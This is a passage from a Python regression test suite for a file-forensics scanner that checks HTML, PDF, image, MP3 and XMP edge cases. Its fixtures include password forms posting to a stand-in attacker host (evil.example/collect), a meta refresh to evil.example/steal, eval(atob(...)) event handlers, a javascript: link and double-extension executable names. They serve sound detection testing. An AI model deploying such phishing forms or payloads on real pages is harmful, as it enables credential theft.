            _f.write(_cdata + b"\x00" * (20 * 1024 * 1024))
        _t0 = _time.perf_counter()
        _bigrep = analyze_file(_big_pdf)
        _bigdt = _time.perf_counter() - _t0
        _btitles = titles(_bigrep)
        check(_bigrep.kind == "pdf" and "抽样扫描首尾部分" in _btitles and "结尾标记之后" in _btitles and _bigdt < 15,
              "超大 PDF 仅抽样扫描首尾部分且保留尾部追加告警", f"{_bigdt:.2f}s {_btitles}")
    except Exception as e:
        check(False, "超大 PDF 仅抽样扫描首尾部分且保留尾部追加告警", f"{type(e).__name__}: {e}")
    print()
    print("== 新一轮审计缺陷回归：HTML / PDF / 图片边界 ==\n")

    # HTML：style/script 内的 <!-- 不应吞掉后续风险内容
    _p_sc = wrb(os.path.join(_extra_dir, "style_comment.html"), b'<html><body><style>/* <!-- */</style><form action="https://evil.example/collect"><input type="password" name="pw"></form></body></html>')
    _r_sc = analyze_file(_p_sc)
    check(_r_sc.kind == "html" and _r_sc.verdict == "danger" and "高风险表单提交" in titles(_r_sc),
          "HTML：<style> 内的 <!-- 不吞掉后续外发表单", f"{_r_sc.kind} {_r_sc.verdict} {titles(_r_sc)}")
    _p_sc2 = wrb(os.path.join(_extra_dir, "style_comment2.html"), b'<html><body><style>.x{content:"<!--"}</style><form action="https://evil.example/x"></form></body></html>')
    _r_sc2 = analyze_file(_p_sc2)
    _p_jsc = wrb(os.path.join(_extra_dir, "script_comment.html"), b'<html><body><script>var s = "<!--"; eval(atob("YWxlcnQoMSk="));</script></body></html>')
    _r_jsc = analyze_file(_p_jsc)
    check(_r_sc2.kind == "html" and _r_sc2.verdict == "danger"
          and _r_jsc.kind == "html" and any("动态解码" in f.detail for f in _r_jsc.findings),
          "HTML：CSS 字符串中的 <!-- 与 <script> 内字符串不吞掉风险特征",
          f"css={_r_sc2.verdict} {titles(_r_sc2)} script={_r_jsc.verdict} {titles(_r_jsc)}")

    # HTML：<base href> 使相对表单 action 提交到外站
    _p_base = wrb(os.path.join(_extra_dir, "base_form.html"), b'<html><head><base href="https://evil.example/"></head><body><form action="collect"><input name="password"></form></body></html>')
    _r_base = analyze_file(_p_base)
    check(_r_base.kind == "html" and _r_base.verdict == "danger" and "高风险表单提交" in titles(_r_base),
          "HTML：<base href> + 相对表单 action 判外发表单", f"{_r_base.kind} {_r_base.verdict} {titles(_r_base)}")

    # 改名 .pdf 的 HTML 强特征嗅探：事件 / meta refresh / javascript:
    _renamed_cases = [
        ("xss.pdf", b'<img src=x onerror="eval(atob(\'YWxlcnQoMSk=\'))">', "warn", "内联事件处理器"),
        ("refresh.pdf", b'<meta http-equiv="refresh" content="0;url=https://evil.example/steal">', "warn", "自动跳转"),
        ("jslink.pdf", b'<a href="javascript:alert(document.domain)">click</a>', "danger", "伪协议"),
    ]
    for _fn, _body, _want_verdict, _detail_kw in _renamed_cases:
        _rr = analyze_file(wrb(os.path.join(_extra_dir, _fn), _body))
        _detail_all = " ".join(f.detail for f in _rr.findings)
        check(_rr.kind == "html" and _rr.verdict == _want_verdict and _detail_kw in _detail_all,
              f"内容嗅探：伪装 {_fn} 的 HTML 强特征识别", f"{_rr.kind} {_rr.verdict} {titles(_rr)}")

    # 双扩展名：.jpe / .cpl
    for _fn in ("invoice.jpe.exe", "invoice.pdf.cpl"):
        _fp = os.path.join(_extra_dir, _fn)
        shutil.copyfile(_exe_src, _fp)
        _er = analyze_file(_fp)
        check("双扩展名" in titles(_er), f"双扩展名补充：{_fn} 被识别", titles(_er))

    # PDF：伪造 /Linearized 不能绕过增量更新告警；真实线性化结构不误报
    _pdf_inc_lin = (
        b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
        b"2 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n"
        b"xref\n0 3\n0000000000 65535 f \n0000000010 00000 n \n0000000060 00000 n \n"
        b"trailer\n<< /Size 3 /Root 1 0 R >>\nstartxref\n120\n%%EOF\n"
        b"3 0 obj\n<< /Producer (Updated) /Linearized 1 >>\nendobj\n"
        b"xref\n0 1\n0000000000 65535 f \n"
        b"trailer\n<< /Size 4 /Root 1 0 R /Prev 120 >>\nstartxref\n240\n%%EOF\n"
    )
    _rep_inc_lin = analyze_file(wrb(os.path.join(_extra_dir, "fake_linearized.pdf"), _pdf_inc_lin))
    check(_rep_inc_lin.verdict == "warn" and "多次保存" in titles(_rep_inc_lin)
          and "线性化" not in titles(_rep_inc_lin),
          "PDF：增量更新中伪造 /Linearized 仍告警多次保存", f"{_rep_inc_lin.verdict} {titles(_rep_inc_lin)}")
    _lin_tpl = (
        b"%PDF-1.4\n1 0 obj\n<< /Linearized 1 /L 0000000000 /H [ 100 200 ] /O 4 /E 300 /N 1 /T 400 >>\nendobj\n"
        b"xref\n0 2\n0000000000 65535 f \n0000000009 00000 n \n"
        b"trailer\n<< /Size 2 /Root 2 0 R /Prev 400 >>\nstartxref\n0\n%%EOF\n"
        b"2 0 obj\n<< /Type /Catalog /Pages 3 0 R >>\nendobj\n"
        b"3 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n"
        b"xref\n0 1\n0000000000 65535 f \n"
        b"trailer\n<< /Size 4 /Root 2 0 R >>\nstartxref\n400\n%%EOF\n"
    )
    _lin_real = _lin_tpl.replace(b"0000000000", ("%010d" % len(_lin_tpl)).encode("ascii"))
    _rep_lin_real = analyze_file(wrb(os.path.join(_extra_dir, "real_linearized.pdf"), _lin_real))
    check(_rep_lin_real.verdict == "clean" and "多次保存" not in titles(_rep_lin_real)
          and "线性化" in titles(_rep_lin_real),
          "PDF：完整线性化参数字典不误报多次保存", f"{_rep_lin_real.verdict} {titles(_rep_lin_real)}")

    # 超大截断 PDF 抽样模式下仍检测缺失 %%EOF
    _big_trunc_pdf = os.path.join(_extra_dir, "huge_truncated.pdf")
    with open(_big_trunc_pdf, "wb") as _f:
        _f.write(b"%PDF-1.4\n1 0 obj\n<< /Title (" + b"A" * (17 * 1024 * 1024) + b") >>\nendobj\n")
    _rep_bigtrunc = analyze_file(_big_trunc_pdf)
    check(_rep_bigtrunc.kind == "pdf" and _rep_bigtrunc.verdict == "warn"
          and "未找到 PDF 结束标记 %%EOF" in titles(_rep_bigtrunc)
          and "抽样扫描首尾部分" in titles(_rep_bigtrunc),
          "PDF：17 MB 截断文件进入抽样模式仍告警缺失 %%EOF",
          f"{_rep_bigtrunc.verdict} {titles(_rep_bigtrunc)}")

    # HTML：异常空注释闭合后仍继续扫描后续风险内容
    _comment_cases = [
        ("html_comment_gt.html", b"<!-->"),
        ("html_comment_dash_gt.html", b"<!--->"),
        ("html_comment_bang_gt.html", b"<!-- x --!>"),
    ]
    for _fn, _cmt in _comment_cases:
        _cbody = b'<html><body>' + _cmt + b'<form action="https://evil.example/collect"><input name="pw"></form></body></html>'
        _rc = analyze_file(wrb(os.path.join(_extra_dir, _fn), _cbody))
        check(_rc.kind == "html" and _rc.verdict == "danger" and "高风险表单提交" in titles(_rc),
              f"HTML：异常空注释 {_cmt!r} 不吞掉后续外发表单",
              f"{_rc.kind} {_rc.verdict} {titles(_rc)}")
    _rc_norm = analyze_file(wrb(os.path.join(_extra_dir, "html_comment_normal.html"),
                                b'<html><body><!-- <form action="https://evil.example/collect"></form> --></body></html>'))
    check(_rc_norm.kind == "html" and _rc_norm.verdict == "clean" and "高风险表单提交" not in titles(_rc_norm),
          "HTML：标准注释内的表单仍不计入外发表单",
          f"{_rc_norm.kind} {_rc_norm.verdict} {titles(_rc_norm)}")

    # HTML：raw-text / RCDATA 内容不应被解析为真实标签
    for _tag in ("textarea", "title", "xmp", "noembed", "noframes", "plaintext"):
        _raw_html = (f'<html><body><{_tag}><form action="https://evil.example/collect"><input name="pw"></form></{_tag}></body></html>').encode("utf-8")
        _rr = analyze_file(wrb(os.path.join(_extra_dir, f"html_raw_{_tag}.html"), _raw_html))
        check(_rr.kind == "html" and _rr.verdict == "clean" and "高风险表单提交" not in titles(_rr),
              f"HTML：<{_tag}> 原始文本中的表单不误报为外发表单",
              f"{_rr.kind} {_rr.verdict} {titles(_rr)}")
    _ri = analyze_file(wrb(os.path.join(_extra_dir, "html_raw_iframe.html"),
                           b'<html><body><iframe><form action="https://evil.example/collect"></form></iframe></body></html>'))
    check(_ri.kind == "html" and _ri.verdict == "warn" and "高风险表单提交" not in titles(_ri)
          and any("iframe" in f.detail for f in _ri.findings),
          "HTML：<iframe> 原始文本中的表单不误报为外发表单",
          f"{_ri.kind} {_ri.verdict} {titles(_ri)}")
    _ro = analyze_file(wrb(os.path.join(_extra_dir, "html_raw_then_form.html"),
                           b'<html><body><textarea><form action="https://evil.example/in"></form></textarea><form action="https://evil.example/out"></form></body></html>'))
    check(_ro.kind == "html" and _ro.verdict == "danger" and "高风险表单提交" in titles(_ro),
          "HTML：原始文本之后的真实外发表单仍被检出",
          f"{_ro.kind} {_ro.verdict} {titles(_ro)}")

    # PDF：抽样路径中流内假 %%EOF 不掩盖缺失结束标记，真实尾部 EOF 不误报
    _big_fake_pdf = os.path.join(_extra_dir, "huge_fake_stream_eof.pdf")
    with open(_big_fake_pdf, "wb") as _f:
        _f.write(b"%PDF-1.4\n1 0 obj\n<< /Title (" + b"A" * (17 * 1024 * 1024) + b") >>\nendobj\n"
                 b"2 0 obj\n<< /Length 8 >>\nstream\n%%EOF\nendstream\nendobj\n")
    _rep_fake_eof = analyze_file(_big_fake_pdf)
    check(_rep_fake_eof.kind == "pdf" and _rep_fake_eof.verdict == "warn"
          and "未找到 PDF 结束标记 %%EOF" in titles(_rep_fake_eof)
          and "抽样扫描首尾部分" in titles(_rep_fake_eof)
          and "结尾标记之后" not in titles(_rep_fake_eof),
          "PDF：抽样路径中流内假 %%EOF 不掩盖缺失结束标记告警",
          f"{_rep_fake_eof.verdict} {titles(_rep_fake_eof)}")
    _big_valid_pdf = os.path.join(_extra_dir, "huge_valid.pdf")
    with open(_big_valid_pdf, "wb") as _f:
        _f.write(b"%PDF-1.4\n1 0 obj\n<< /Title (" + b"A" * (17 * 1024 * 1024) + b") >>\nendobj\n"
                 b"xref\n0 2\n0000000000 65535 f \n0000000009 00000 n \n"
                 b"trailer\n<< /Size 2 /Root 1 0 R >>\nstartxref\n0\n%%EOF\n")
    _rep_big_valid = analyze_file(_big_valid_pdf)
    check(_rep_big_valid.kind == "pdf" and _rep_big_valid.verdict == "clean"
          and "抽样扫描首尾部分" in titles(_rep_big_valid)
          and "只有一次完整的保存结构" in titles(_rep_big_valid)
          and "未找到 PDF 结束标记 %%EOF" not in titles(_rep_big_valid)
          and "结尾标记之后" not in titles(_rep_big_valid),
          "PDF：抽样路径真实尾部 %%EOF 不误报缺失或尾部追加",
          f"{_rep_big_valid.verdict} {titles(_rep_big_valid)}")
    _rep_unterm = analyze_file(wrb(os.path.join(_extra_dir, "unterminated_stream_eof.pdf"),
                                   b"%PDF-1.4\n1 0 obj\n<< /Length 20 >>\nendobj\n2 0 obj\n<< >>\nstream\n"
                                   + b"X" * 40 + b"\n%%EOF\n"))
    check(_rep_unterm.kind == "pdf" and _rep_unterm.verdict == "warn"
          and "未找到 PDF 结束标记 %%EOF" in titles(_rep_unterm),
          "PDF：未结束流内假 %%EOF 不掩盖缺失结束标记告警",
          f"{_rep_unterm.verdict} {titles(_rep_unterm)}")

    # 超大像素 PNG：DecompressionBombError 不应判为损坏/危险
    _w, _h = 30000, 6000
    _cobj = _zlib.compressobj(9)
    _parts = []
    _row = b"\x00" + b"\x00" * _w
    for _ in range(_h):
        _c = _cobj.compress(_row)
        if _c:
            _parts.append(_c)
    _parts.append(_cobj.flush())

    def _png_chunk(_t, _d):
        return _struct.pack(">I", len(_d)) + _t + _d + _struct.pack(">I", _binascii.crc32(_t + _d) & 0xffffffff)
    _huge_png = (b"\x89PNG\r\n\x1a\n"
                 + _png_chunk(b"IHDR", _struct.pack(">IIBBBBB", _w, _h, 8, 0, 0, 0, 0))
                 + _png_chunk(b"IDAT", b"".join(_parts))
                 + _png_chunk(b"IEND", b""))
    _rep_huge = analyze_file(wrb(os.path.join(_extra_dir, "huge_pixels.png"), _huge_png))
    check(_rep_huge.kind == "png" and _rep_huge.verdict == "clean"
          and "图片像素过大，已跳过完整解码" in titles(_rep_huge)
          and "图片未通过完整性校验" not in titles(_rep_huge)
          and "图片解码失败" not in titles(_rep_huge),
          "PNG：超过 Pillow 炸弹阈值的合法大图只跳过解码不判危险",
          f"{_rep_huge.kind} {_rep_huge.verdict} {titles(_rep_huge)}")

    # MP3：ID3v2 标签与首个音频帧之间的较大空白应被提示（条件方向回归）
    _mp3_frame = bytes([0xFF, 0xFB, 0x90, 0x00]) + b"\x00" * (144 * 128000 // 44100 - 4)
    _mp3_gap = b"ID3\x03\x00\x00\x00\x00\x00\x00" + b"X" * 5000 + _mp3_frame * 4
    _r_gap = analyze_file(wrb(os.path.join(_extra_dir, "id3_gap_5000.mp3"), _mp3_gap))
    check(_r_gap.kind == "mp3" and "ID3v2 标签与首个音频帧之间有较大空白" in titles(_r_gap),
          "MP3：ID3v2 标签与首个音频帧间超过 4KB 空白会提示",
          f"{_r_gap.kind} {_r_gap.verdict} {titles(_r_gap)}")
    _mp3_small_gap = b"ID3\x03\x00\x00\x00\x00\x00\x00" + b"X" * 16 + _mp3_frame * 4
    _r_sgap = analyze_file(wrb(os.path.join(_extra_dir, "id3_gap_small.mp3"), _mp3_small_gap))
    check(_r_sgap.kind == "mp3" and "ID3v2 标签与首个音频帧之间有较大空白" not in titles(_r_sgap),
          "MP3：小于 4KB 的标签填充不误报较大空白",
          f"{_r_sgap.kind} {_r_sgap.verdict} {titles(_r_sgap)}")

    # 历史台账：修订回退告警必须进入 diff 输出，重复 record 不能覆盖历史最大 revision
    from filetruth import history as _hist_fix
    from filetruth import batch as _batch_fix
    _old_cfg_fix = os.environ.get("FILETRUTH_CONFIG_DIR")
    _cfg_fix = os.path.join(_extra_dir, "cfg_hist_fix")
    os.makedirs(_cfg_fix, exist_ok=True)
    os.environ["FILETRUTH_CONFIG_DIR"] = _cfg_fix
    try:
        _hroot_fix = os.path.join(_extra_dir, "hist_rev_fix")
        os.makedirs(_hroot_fix, exist_ok=True)
        _hdoc = os.path.join(_hroot_fix, "doc.docx")

        def _make_rev_docx(rev):
            with _zipfile.ZipFile(_hdoc, "w") as _z:
                _z.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>')
                _z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>')
                _z.writestr("docProps/core.xml", f'<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><cp:revision>{rev}</cp:revision></cp:coreProperties>')

        _make_rev_docx(5)
        _hist_fix.record_scan(_hroot_fix, workers=1)
        _make_rev_docx(3)
        _rev_res = _hist_fix.diff_latest(_hroot_fix)
        _rev_ch = (_rev_res["entries"][0].get("changes") or {}) if _rev_res and _rev_res.get("entries") else {}
        _rev_txt = _hist_fix.render_diff(_rev_res) if _rev_res else ""
        check(any(x.get("title") == "修订版本号回退" for x in (_rev_ch.get("findings") or []))
              and "修订版本号回退" in _rev_txt and "Revision 5" in _rev_txt and "当前为 3" in _rev_txt,
              "历史台账：修订回退告警及原因进入 diff/render_diff 输出",
              f"changes={_rev_ch} text={_rev_txt[:300]!r}")
        _hist_fix.record_scan(_hroot_fix, workers=1)
        _r_after = analyze_file(_hdoc)
        _rev_db = None
        try:
            import sqlite3 as _sqlite3
            _conn_fix = _sqlite3.connect(os.path.join(_cfg_fix, "history.db"))
            _row_fix = _conn_fix.execute("SELECT revision FROM meta_history WHERE path LIKE '%doc.docx'").fetchone()
            _conn_fix.close()
            _rev_db = _row_fix[0] if _row_fix else None
        except Exception:
            _rev_db = None
        check(_r_after.verdict == "warn" and "修订版本号回退" in titles(_r_after) and _rev_db == 5,
              "历史台账：低 revision 重新 record 后仍保留历史最大值并继续报告回退",
              f"verdict={_r_after.verdict} titles={titles(_r_after)} meta={_rev_db}")
    finally:
        if _old_cfg_fix is None:
            os.environ.pop("FILETRUTH_CONFIG_DIR", None)
        else:
            os.environ["FILETRUTH_CONFIG_DIR"] = _old_cfg_fix

    # 历史台账：只遍历一次目录，防止两次遍历之间增删文件导致索引错配
    _race_root = os.path.join(_extra_dir, "hist_race_fix")
    os.makedirs(_race_root, exist_ok=True)
    _race_a = os.path.join(_race_root, "a.txt")
    _race_b = os.path.join(_race_root, "b.txt")
    wrb(_race_a, b"AAAA")
    wrb(_race_b, b"BBBB")
    _race_stale = _hist_fix.collect_files([_race_root], recursive=True)
    os.remove(_race_a)
    _orig_hist_collect = _hist_fix.collect_files
    _orig_batch_collect = _batch_fix.collect_files
    _race_db = os.path.join(_extra_dir, "hist_race_fix.db")

    def _forbid_second_collect(*a, **k):
        raise AssertionError("scan_paths performed a second directory walk")

    try:
        _hist_fix.collect_files = lambda paths, recursive=True: _race_stale
        _batch_fix.collect_files = _forbid_second_collect
        _race_info = _hist_fix.record_scan(_race_root, db_path=_race_db, workers=1)
    finally:
        _hist_fix.collect_files = _orig_hist_collect
        _batch_fix.collect_files = _orig_batch_collect
    _race_rows = {}
    try:
        import sqlite3 as _sqlite3
        _conn_race = _sqlite3.connect(_race_db)
        for _rel, _path, _sha, _kl in _conn_race.execute("SELECT rel, path, sha256, kind_label FROM entries").fetchall():
            _race_rows[_rel] = (_path, _sha, _kl)
        _conn_race.close()
    except Exception:
        _race_rows = {}
    _hash_b = hashlib.sha256(b"BBBB").hexdigest()
    _row_a = _race_rows.get("a.txt")
    _row_b = _race_rows.get("b.txt")
    check(_race_info.get("file_count") == 2 and _row_b and _row_b[1] == _hash_b
          and (not _row_a or (_row_a[1] == "" and _row_a[2] == "分析失败")),
          "历史台账：record_scan 仅遍历一次，文件消失时不把其他文件哈希/事实错配到该路径",
          f"info={_race_info} rows={_race_rows}")

    # MP3：Layer I 帧长按规范先计算再向下取整（12*bitrate/samplerate + padding）*4
    _l1_h = bytes([0xFF, 0xFF, 0x40, 0x00])
    _l1_frame = _l1_h + b"\x00" * (139 - 4)
    _r_l1 = analyze_file(wrb(os.path.join(_extra_dir, "layer1_128k_44100.mp3"), _l1_frame * 8))
    check(_r_l1.kind == "mp3" and _r_l1.verdict == "clean"
          and any("MPEG-1 Layer I, 128 kbps, 44100 Hz" in str(v) for _, v in _r_l1.facts)
          and "未找到有效的 MPEG 音频帧" not in titles(_r_l1),
          "MP3：Layer I 合法帧长 139 能识别且不误报",
          f"{_r_l1.kind} {_r_l1.verdict} {titles(_r_l1)} facts={_r_l1.facts}")
    _l1_pad_h = bytes([0xFF, 0xFF, 0x42, 0x00])
    _l1_pad_frame = _l1_pad_h + b"\x00" * (143 - 4)
    _r_l1p = analyze_file(wrb(os.path.join(_extra_dir, "layer1_128k_pad1.mp3"), _l1_pad_frame * 8))
    check(_r_l1p.kind == "mp3" and _r_l1p.verdict == "clean"
          and "未找到有效的 MPEG 音频帧" not in titles(_r_l1p),
          "MP3：Layer I padding=1 帧长 143 能识别",
          f"{_r_l1p.kind} {_r_l1p.verdict} {titles(_r_l1p)}")
    _l1_wrong = _l1_h + b"\x00" * (136 - 4)
    _r_l1w = analyze_file(wrb(os.path.join(_extra_dir, "layer1_wrong_len136.mp3"), _l1_wrong * 8))
    check(_r_l1w.kind == "mp3" and "未找到有效的 MPEG 音频帧" in titles(_r_l1w),
          "MP3：Layer I 错误帧长 136 不再被判为有效帧链",
          f"{_r_l1w.kind} {_r_l1w.verdict} {titles(_r_l1w)}")

    # MP3：FF FE 开头的带 CRC Layer I 帧头不能被当成 UTF-16LE BOM 排除
    _crc_h = bytes([0xFF, 0xFE, 0x14, 0x00])
    _crc_frame = _crc_h + b"\x00" * (32 - 4)
    _r_crc = analyze_file(wrb(os.path.join(_extra_dir, "crc_fffe_layer1.mp3"), _crc_frame * 8))
    check(_r_crc.kind == "mp3" and _r_crc.verdict == "clean"
          and any("MPEG-1 Layer I, 32 kbps, 48000 Hz" in str(v) for _, v in _r_crc.facts),
          "MP3：FF FE 带 CRC 合法帧头识别为 MP3",
          f"{_r_crc.kind} {_r_crc.verdict} {titles(_r_crc)} facts={_r_crc.facts}")
    _utf16_txt = b"\xff\xfe" + ("plain utf16 text " * 40).encode("utf-16le")
    _r_u16 = analyze_file(wrb(os.path.join(_extra_dir, "utf16_bom.txt"), _utf16_txt))
    check(_r_u16.kind == "text",
          "文本：UTF-16LE BOM 普通文本不被误判为 MP3",
          f"{_r_u16.kind} {_r_u16.verdict}")

    # XMP：只有真实容器中的 XMP 块才参与扫描，EXIF UserComment 里的伪 XMP 不得触发告警/时间线事件
    from PIL import Image as _XPILImage
    _fake_xmp = ('<?xpacket begin=""?><x:xmpmeta xmlns:x="adobe:ns:meta/">'
                 '<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
                 '<rdf:Description xmlns:xmp="http://ns.adobe.com/xap/1.0/" '
                 'xmp:CreatorTool="Adobe Photoshop 25.0" xmp:CreateDate="2024-06-01T12:00:00+08:00" '
                 'xmp:ModifyDate="2024-06-02T12:00:00+08:00"/>'
                 '</rdf:RDF></x:xmpmeta><?xpacket end="w"?>').encode("utf-8")
    _x_im = _XPILImage.new("RGB", (32, 24), (100, 120, 140))
    _x_exif = _XPILImage.Exif()
    _x_exif[0x8769] = {37510: b"ASCII\x00\x00\x00" + _fake_xmp}
    _fake_jpg = wrb(os.path.join(_extra_dir, "fake_xmp_in_usercomment.jpg"), b"")
    _x_im.save(_fake_jpg, "JPEG", exif=_x_exif, quality=90)
    _r_fake = analyze_file(_fake_jpg)
    _fake_xmp_warn = [f.title for f in _r_fake.findings if "XMP" in f.title or "编辑软件" in f.title]
    _fake_xmp_ev = [e for e in _r_fake.timeline.get("events", []) if e.get("source") == "XMP"]
    check(_r_fake.kind == "jpeg" and _r_fake.verdict == "clean" and not _fake_xmp_warn and not _fake_xmp_ev,
          "XMP：EXIF UserComment 中伪 XMP 不触发 Photoshop 告警或 XMP 时间线事件",
          f"{_r_fake.kind} {_r_fake.verdict} warn={_fake_xmp_warn} events={_fake_xmp_ev}")
    _real_xmp_jpg = wrb(os.path.join(_extra_dir, "real_xmp_app1.jpg"), b"")
    _jpg_raw = open(_fake_jpg, "rb").read()
    _xmp_body = b"http://ns.adobe.com/xap/1.0/\x00" + _fake_xmp
    _app1 = b"\xff\xe1" + _struct.pack(">H", len(_xmp_body) + 2) + _xmp_body
    wrb(_real_xmp_jpg, _jpg_raw[:2] + _app1 + _jpg_raw[2:])
    _r_realx = analyze_file(_real_xmp_jpg)
    check(_r_realx.verdict == "warn" and "XMP 元数据记录显示经过编辑软件处理" in titles(_r_realx)
          and any(e.get("source") == "XMP" for e in _r_realx.timeline.get("events", [])),
          "XMP：真实 JPEG APP1 XMP 块仍正常触发告警与时间线",
          f"{_r_realx.verdict} {titles(_r_realx)} events={_r_realx.timeline.get('events')}")
    # 大 IDAT 之后的真实 PNG XMP 块不能被截断扫描漏掉
    _lw, _lh = 900, 900
    _lraw = b"".join(b"\x00" + b"\x40" * (_lw * 3) for _ in range(_lh))
    _lz = _zlib.compress(_lraw, 0)
    _litxt = b"XML:com.adobe.xmp\x00\x00\x00\x00\x00" + _fake_xmp
    _lpng = (b"\x89PNG\r\n\x1a\n"
             + _png_chunk(b"IHDR", _struct.pack(">IIBBBBB", _lw, _lh, 8, 2, 0, 0, 0))
             + _png_chunk(b"IDAT", _lz)
             + _png_chunk(b"iTXt", _litxt)
             + _png_chunk(b"IEND", b""))
    _r_bigpng = analyze_file(wrb(os.path.join(_extra_dir, "large_idat_then_xmp.png"), _lpng))
    check(len(_lz) > 2 * 1024 * 1024 and _r_bigpng.verdict == "warn"
          and "XMP 元数据记录显示经过编辑软件处理" in titles(_r_bigpng)
          and any(e.get("source") == "XMP" for e in _r_bigpng.timeline.get("events", [])),
          "XMP：PNG 超过 2MB 的 IDAT 之后追加的真实 XMP 块仍被解析",
          f"zlen={len(_lz)} {_r_bigpng.verdict} {titles(_r_bigpng)}")
    # GIF XMP DataXMP 应用扩展块可解析，普通注释中的伪 XMP 不触发
    import io as _io
    _gif_bio = _io.BytesIO()
    _x_im.save(_gif_bio, "GIF")
    _gsrc = _gif_bio.getvalue()
    _gsub = b""
    for _gi in range(0, len(_fake_xmp), 255):
        _gp = _fake_xmp[_gi:_gi + 255]
        _gsub += bytes([len(_gp)]) + _gp
    _gext = b"\x21\xff\x0bXMP DataXMP" + _gsub + b"\x00"
    _r_gifx = analyze_file(wrb(os.path.join(_extra_dir, "real_gif_xmp.gif"), _gsrc[:-1] + _gext + b"\x3b"))
    _gcomment = b"XMP comment: " + _fake_xmp
    _gcsub = b"".join(bytes([len(_gcomment[_gj:_gj + 255])]) + _gcomment[_gj:_gj + 255]
                      for _gj in range(0, len(_gcomment), 255))
    _r_gifc = analyze_file(wrb(os.path.join(_extra_dir, "fake_gif_comment.gif"),
                               _gsrc[:-1] + b"\x21\xfe" + _gcsub + b"\x00\x3b"))
    check(_r_gifx.verdict == "warn" and "XMP 元数据记录显示经过编辑软件处理" in titles(_r_gifx)
          and any(e.get("source") == "XMP" for e in _r_gifx.timeline.get("events", []))
          and _r_gifc.verdict == "clean" and "XMP 元数据记录显示经过编辑软件处理" not in titles(_r_gifc),
          "XMP：GIF XMP 扩展可解析且注释伪 XMP 不误报",
          f"real={_r_gifx.verdict} {titles(_r_gifx)} fake={_r_gifc.verdict} {titles(_r_gifc)}")

    from filetruth.xmp import extract_xmp_packets as _xmp_packets
    _bt_off = 16 + 8 + 20 + 8
    _btiff = (b"II+\x00" + _struct.pack("<HHQ", 8, 0, 16)
              + _struct.pack("<Q", 1)
              + _struct.pack("<HHQQ", 700, 1, len(_fake_xmp), _bt_off)
              + _struct.pack("<Q", 0) + _fake_xmp)
    _bt_pkts = _xmp_packets(_btiff)
    check(len(_bt_pkts) == 1 and _bt_pkts[0] == _fake_xmp,
          "XMP：BigTIFF 标签 700 的真实 XMP 块可解析",
          f"packets={len(_bt_pkts)}")

    # 历史台账：diff_latest 遇到遍历后消失的文件不应整体失败
    _diff_race_root = os.path.join(_extra_dir, "hist_diff_race")
    os.makedirs(_diff_race_root, exist_ok=True)
    _diff_a = os.path.join(_diff_race_root, "keep.txt")
    _diff_b = os.path.join(_diff_race_root, "vanish.txt")
    wrb(_diff_a, b"KEEP")
    wrb(_diff_b, b"GONE")
    _diff_db = os.path.join(_extra_dir, "hist_diff_race.db")
    _hist_fix.record_scan(_diff_race_root, db_path=_diff_db, workers=1)
    os.remove(_diff_b)
    _orig_diff_collect = _hist_fix.collect_files
    try:
        _hist_fix.collect_files = lambda paths, recursive=True: [_diff_a, _diff_b]
        _diff_res = _hist_fix.diff_latest(_diff_race_root, db_path=_diff_db)
    finally:
        _hist_fix.collect_files = _orig_diff_collect
    _diff_deleted = [e["rel"] for e in (_diff_res or {}).get("entries", []) if e.get("status") == "deleted"]
    check(bool(_diff_res) and _diff_deleted == ["vanish.txt"]
          and _diff_res.get("summary", {}).get("same") == 1,
          "历史台账：diff_latest 遇到遍历后消失的文件按删除处理不崩溃",
          f"res={_diff_res.get('summary') if _diff_res else None} deleted={_diff_deleted}")

    # HTML：超长畸形标签不得触发二次方切片卡顿，且后续表单仍能检出
    import time as _time_perf
    _long_tag_html = b'<html><body><div ' + b'=' * 600000 + b'><form action="https://evil.example/collect"><input name="pw"></form></body></html>'
    _long_tag_path = wrb(os.path.join(_extra_dir, "long_malformed_tag.html"), _long_tag_html)
    _t_perf = _time_perf.time()
    _r_long = analyze_file(_long_tag_path)
    _dt_perf = _time_perf.time() - _t_perf
    check(_r_long.kind == "html" and _r_long.verdict == "danger" and "高风险表单提交" in titles(_r_long)
          and _dt_perf < 5.0,
          "HTML：超长畸形标签解析近线性且后续表单不丢失",
          f"dt={_dt_perf:.3f}s kind={_r_long.kind} verdict={_r_long.verdict} titles={titles(_r_long)}")
    shutil.rmtree(_extra_dir, ignore_errors=True)

    print()
    print(f"结果: {passed} passed, {failed} failed")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())